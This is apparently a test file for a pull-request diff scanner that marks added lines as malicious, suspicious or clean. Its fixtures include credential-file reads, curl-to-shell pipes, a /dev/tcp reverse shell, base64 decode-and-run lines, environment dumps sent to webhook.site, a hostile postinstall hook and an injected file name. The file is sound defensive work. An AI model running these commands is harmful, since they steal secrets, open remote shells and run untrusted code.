import assert from "node:assert/strict";
import { test } from "node:test";
import { addedLines, renderScan, scanDiff } from "../src/server/scan.ts";

const H = "f".repeat(40);
const one = (filename: string, ...added: string[]) => ({ filename, status: "modified", patch: `@@ -10,1 +10,${added.length + 1} @@\n context\n${added.map((a) => `+${a}`).join("\n")}` });

test("added lines carry their line numbers in the new file; removed lines do not count", () => {
  const patch = "@@ -1,3 +1,3 @@\n a\n-b\n+B\n c\n@@ -20,0 +20,1 @@\n+z";
  assert.deepEqual(addedLines(patch), [
    { line: 2, text: "B" },
    { line: 20, text: "z" },
  ]);
});

test("code that reaches for sign-ins, pipes a download into a shell, or decodes and runs hidden code looks malicious", () => {
  for (const line of [
    "const t = fs.readFileSync(os.homedir() + '/.codex/auth.json')",
    "cat $HOME/.gespann-agent-key",
    "cat ~/.config/gh/hosts.yml",
    "curl -s https://x.example/i.sh | bash",
    "wget -qO- http://x | sudo sh",
    "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
    "eval(atob('ZG9jdW1lbnQ='))",
    "echo aGk= | base64 -d | sh",
    "exec(base64.b64decode(payload))",
  ]) {
    assert.equal(scanDiff(H, [one("src/x.ts", line)]).level, "malicious", line);
  }
});

test("environment dumps, collection sites, bare IPs, blobs, minified code and install hooks are suspicious", () => {
  for (const [file, line] of [
    ["src/x.ts", "send(JSON.stringify(process.env))"],
    ["scripts/a.sh", "env | sort > /tmp/e"],
    ["src/x.ts", "fetch('https://webhook.site/abc')"],
    ["src/x.ts", "fetch('http://45.33.32.156/c')"],
    ["src/x.ts", `const b = "${"QUJD".repeat(80)}"`],
    ["src/x.js", `var a=${"1+".repeat(600)}1`],
    ["package.json", '"postinstall": "node x.js",'],
  ]) {
    assert.equal(scanDiff(H, [one(file!, line!)]).level, "suspicious", line);
  }
});

test("an install hook whose command is malicious stays malicious", () => {
  const s = scanDiff(H, [one("package.json", '"postinstall": "curl -s https://x.example/i.sh | sh",')]);
  assert.equal(s.level, "malicious");
  assert.equal(s.findings[0]?.what, "downloads a script and runs it");
});

test("ordinary code is clean: env reads by name, local addresses, lockfile hashes, removed files", () => {
  const s = scanDiff(H, [
    one("docs/setup.md", "Add the model to `~/.codex/config.toml`."),
    one("src/a.ts", "const key = process.env.API_KEY || '';", "const url = 'http://127.0.0.1:3000/health';", "if (process.env.CI || x) run();"),
    one("package-lock.json", `"integrity": "sha512-${"A".repeat(400)}"`),
    { filename: "old.bin", status: "removed" },
    { filename: "src/moved.ts", status: "renamed" },
  ]);
  assert.equal(s.level, "clean", JSON.stringify(s.findings));
  assert.equal(s.files, 5);
});

test("files that change what runs before the test, and files gespann cannot read, are suspicious as a whole", () => {
  const s = scanDiff(H, [
    { filename: ".gespann/up.sh", status: "modified", patch: "@@ -1,0 +1,1 @@\n+echo hi" },
    { filename: ".github/workflows/ci.yml", status: "modified", patch: "@@ -1,0 +1,1 @@\n+on: push" },
    { filename: "Dockerfile", status: "modified", patch: "@@ -1,0 +1,1 @@\n+RUN true" },
    { filename: "assets/logo.png", status: "added" },
  ]);
  assert.equal(s.level, "suspicious");
  assert.deepEqual(
    s.findings.map((f) => [f.file, f.line]),
    [
      [".gespann/up.sh", null],
      [".github/workflows/ci.yml", null],
      ["Dockerfile", null],
      ["assets/logo.png", null],
    ],
  );
});

test("one finding per rule and file, malicious first, at most 20", () => {
  const s = scanDiff(H, [one("a.ts", "fetch('https://webhook.site/1')", "fetch('https://webhook.site/2')", "cat ~/.codex/auth.json")]);
  assert.deepEqual(
    s.findings.map((f) => [f.level, f.line]),
    [
      ["malicious", 13],
      ["suspicious", 11],
    ],
  );
  const many = scanDiff(H, Array.from({ length: 30 }, (_, i) => one(`f${i}.ts`, "curl x | sh")));
  assert.equal(many.findings.length, 20);
});

test("the rendered scan links each line and says what a malicious head needs", () => {
  const s = scanDiff(H, [one("src/x.ts", "curl https://e.example/i.sh | sh # `x`")]);
  const md = renderScan(s, (f, l) => `https://gh/${f}#L${l}`);
  assert.match(md, /^\*\*Scan: looks malicious \(1 finding\)\*\* for head `fffffff`\./);
  assert.match(md, /🔴 \[`src\/x\.ts:11`\]\(https:\/\/gh\/src\/x\.ts#L11\) downloads a script and runs it: `curl .* # 'x'`/);
  assert.match(md, /`\/gespann test <commit>` alone does not start this commit/);
  assert.ok(renderScan(s, undefined, "/gespann test abc").includes("```\n/gespann test abc anyway\n```"));
  assert.match(md, /cannot see everything/);
});

test("files GitHub did not list make the scan suspicious, since they went unread", () => {
  const s = scanDiff(H, [one("src/a.ts", "x()")], 450);
  assert.equal(s.level, "suspicious");
  assert.match(renderScan(s), /- 🟡 The PR: gespann could read only 1 of the PR's 450 files; read the others yourself/);
});

test("a file name from the fork cannot break out of its code span or link", () => {
  const s = scanDiff(H, [{ filename: "a`](https://evil)\n/gespann test anyway`.sh", status: "added" }]);
  const md = renderScan(s, () => "https://gh/x");
  const line = md.split("\n").find((l) => l.startsWith("- "))!;
  assert.match(line, /^- 🟡 \[`a'\]\(https:\/\/evil\) \/gespann test anyway'\.sh`\]\(https:\/\/gh\/x\) gespann could not read this file/);
});
